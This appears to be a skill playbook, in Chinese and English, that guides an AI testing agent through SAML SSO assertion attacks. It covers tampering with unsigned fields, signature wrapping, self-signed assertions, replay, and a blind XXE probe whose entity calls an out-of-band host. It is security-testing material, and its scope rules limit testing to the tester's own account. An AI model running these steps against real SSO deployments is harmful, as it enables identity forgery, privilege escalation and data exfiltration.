---
name: saml-sso-assertion-attacks
description: >-
  SAML SSO assertion attack playbook. Use when testing signature validation, assertion wrapping, audience restrictions, ACS handling, XML trust boundaries, and enterprise SSO flaws.
---

> **P3-CORE-SPLIT**：本 playbook 体量以概念 / 检测表为主，且具体 RPC 序列已内嵌于下方「网页流执行适配」段（含完整 SAML 篡改/重放/XXE 探针序列），核心即完整，无需独立 `references/` 细节层。落库 finding 仍须对照本 playbook 的 checklist / CWE·OWASP 口径。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：SAML 是**XML + 签名**的组合，天然同时暴露 XXE（不安全的 XML 解析）与签名绕过（不校验/校验错）两条路，是**一个入口两条高危路径**的典型。思维要点：**签名覆盖范围（哪些节点被签、哪些没签）** 是核心——如果攻击者能改一个"不在签名范围内"的节点（如 `Conditions/AudienceRestriction`、`SubjectConfirmationData/NotOnOrAfter`、`Advice`、注入新 `AttributeStatement`），就能在签名合法的前提下提权/延长有效期。另一条是 IdP/SP 角色判断错：谁签的、验谁的、是不是本 site's IdP。
>
> ② **怎么构造（变形清单）**：
> - **签名覆盖判定**：修改断言里的 `NotOnOrAfter`（过期时间）→ 签名仍有效 = 过期约束可绕 · 在签名节点外插入新的 `AttributeStatement`/加 `Role=admin` 属性 → 仍被接受 = 属性可注入提权 · 换 `InResponseTo` 复用
> - **签名验证绕过**：用**同一份 SP 侧可获得的公开元数据/cert** 伪造/重签（自签一张断言看是否被接受）· 断言里自带 `KeyInfo` 指向自控证书 → 看 SP 是否信任断言自带的密钥（严重）
> - **XPath/DSig 包装攻击（XSW）**：把原签名挪到被忽略的副本里，外面放篡改后的断言（3 种变体：同元素嵌套/移到子元素/移到外层）—— **签名字符串本身没变，但 XPath 取到的是篡改版**
> - **XXE 面**（若 SP 解析 XML 未禁外部实体）：同 `xxe-xml-external-entity` 的盲带外法，用 `webhook.start` 判外连
> - **重放**：`InResponseTo` / 断言 ID 去重是否有效（同一断言用两次）
> - **JWT 格式 SAML**（现代实现）：退化成 `jwt-oauth-token-attacks` 的验签思路（`alg:none`、密钥混淆）
>
> ③ **怎么判成功/失败信号**：
> - 铁证：**用自己账号的 IdP 登录一次，抓一份真实断言 → 改其中未签名字段 → 重放 → SP 侧身份/属性发生未授权变化**（如多出 Role=admin）
> - 判定需要对照：修改前后 `repeater.send` 的响应（属性差异）· 用 `packet.search`/`match` 定位断言字段
> - 失败信号：签名校验失败（`Signature validation failed`）→ 说明覆盖完整，本路径不成立；IdP 侧拒绝重放 → 重放面不成立
> - 区分"SP 没验签"与"IdP 验了但 SP 信任断言自带 KeyInfo"：后者表现为**自签断言被接受**（比前者更隐蔽也更高危）
>
> ④ **失败换哪个维度**：① 换签名覆盖角度（从"改未签名字段"到"XSW 包装"）② 换角色（SP 侧 / IdP 侧 / 双方）③ 换断言格式（SAML2 XML / JWT 格式）④ 换 XML 解析层（XXE 面独立验）⑤ 换时序（过期/重放类要现取现改，不要拿旧断言）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 抓一份真实断言（走一次完整 SSO 登录）
> browser.navigateAndCapture {"url":"<SP 登录入口>","waitMs":3000,"filter":"SAML|saml"}
> packet.search {"query":"SAMLResponse|SAMLRequest|RelayState"}
> packet.detail {"packetId":<n>}                   # 取 base64 断言
> # 2) 解码看结构（不手搓 base64）
> codec.decode {"op":"base64","input":"<断言 base64>"}
> # 3) 改未签名字段（NotOnOrAfter / AudienceRestriction）
> codec.encode {"op":"base64","input":"<改后 XML>"}
> repeater.send {"request":{"method":"POST","url":"<SP ACS>","body":{"SAMLResponse":"<改后断言>","RelayState":"<原值>"}},"includeBody":false,"match":"Role|Name|Attribute|error|invalid"}
> # 4) 属性注入（在未签名节点加 Role）
> # 5) XSW 包装三种变体 + 自签断言，逐个重放
> intruder.run {"target":{"method":"POST","url":"<SP ACS>"},"positions":{"SAMLResponse":"§"},"payloads":[...3 种 XSW 变体...],"mode":"sniper","onlyAnomalies":true}
> # 6) XXE 盲带外（若解析器未禁实体）
> webhook.start {"port":0}
> repeater.send {"request":{...,"body":{"SAMLResponse":"<含 <!ENTITY x SYSTEM "http://$OOB_HOST:<port>/xxe"> 的 XML>"}}}
> webhook.list {}
> ```
>
> ⑥ **判定的硬门槛**：SAML 类**必须有"签名有效但内容被篡改且被接受"的实证**（拿到未授权的身份/属性变化）。仅"用了 SAML"、仅"抓到一份断言"**不构成发现**；仅 422/校验失败也要如实记为"未发现"。
>
> ⑦ **红线**：**只用自己账号的 IdP 登录**、只改自己那份断言，**绝不伪造他人身份断言**（不生成他人 NameID/伪造认证上下文）；XXE 探测只打本地 `webhook.start`，不外连第三方 DTD；不重放他人断言（不跨账号抓包）；不落地恶意 jar/公钥到目标环境。


# SKILL: SAML SSO and Assertion Attacks — Signature Validation, Binding, and Trust Confusion

> **AI LOAD INSTRUCTION**: Use this skill when the target uses SAML-based SSO and you need to validate assertion trust: signature coverage, audience and recipient checks, ACS handling, XML parsing weaknesses, and IdP/SP confusion.

> **执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）

- **触发关键词**：`signature validation`、`assertion wrapping`、`audience restrictions`、`ACS handling`
- **核心检测**：详见正文各 §
- **验证要点**：
  - Inspect which XML nodes are signed and which attributes drive account binding
  - Compare SP-initiated and IdP-initiated flows
  - Test replay, altered attributes, and assertion placement confusion
  - signature validation: unsigned assertion accepted, wrong node signed, signature wrapping
  - issuer trust: wrong IdP accepted or multi-tenant issuer confusion

## 1. WHEN TO LOAD THIS SKILL

Load when:

- Enterprise SSO uses SAML requests or responses
- You see `SAMLRequest`, `SAMLResponse`, XML assertions, or ACS endpoints
- Login flows involve an external IdP and browser POST/redirect binding

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| signature validation | unsigned assertion accepted, wrong node signed, signature wrapping |
| audience and recipient | weak `Audience`, `Recipient`, `Destination`, or ACS validation |
| issuer trust | wrong IdP accepted or multi-tenant issuer confusion |
| replay and freshness | missing `InResponseTo`, weak `NotBefore` / `NotOnOrAfter` enforcement |
| account mapping | email-only binding, case folding, unverified attributes |
| XML parser behavior | XXE-like parser issues or unsafe transforms around SAML documents |

## 3. QUICK TRIAGE

1. Capture one full login round trip.
2. Inspect which XML nodes are signed and which attributes drive account binding.
3. Compare SP-initiated and IdP-initiated flows.
4. Test replay, altered attributes, and assertion placement confusion.

## 4. RELATED ROUTES

- XML parser attack depth: [xxe xml external entity](../xxe-xml-external-entity/SKILL.md)
- OAuth or OIDC SSO alternatives: [oauth oidc misconfiguration](../oauth-oidc-misconfiguration/SKILL.md)
- Auth boundary issues after SSO: [authbypass authentication flaws](../authbypass-authentication-flaws/SKILL.md)
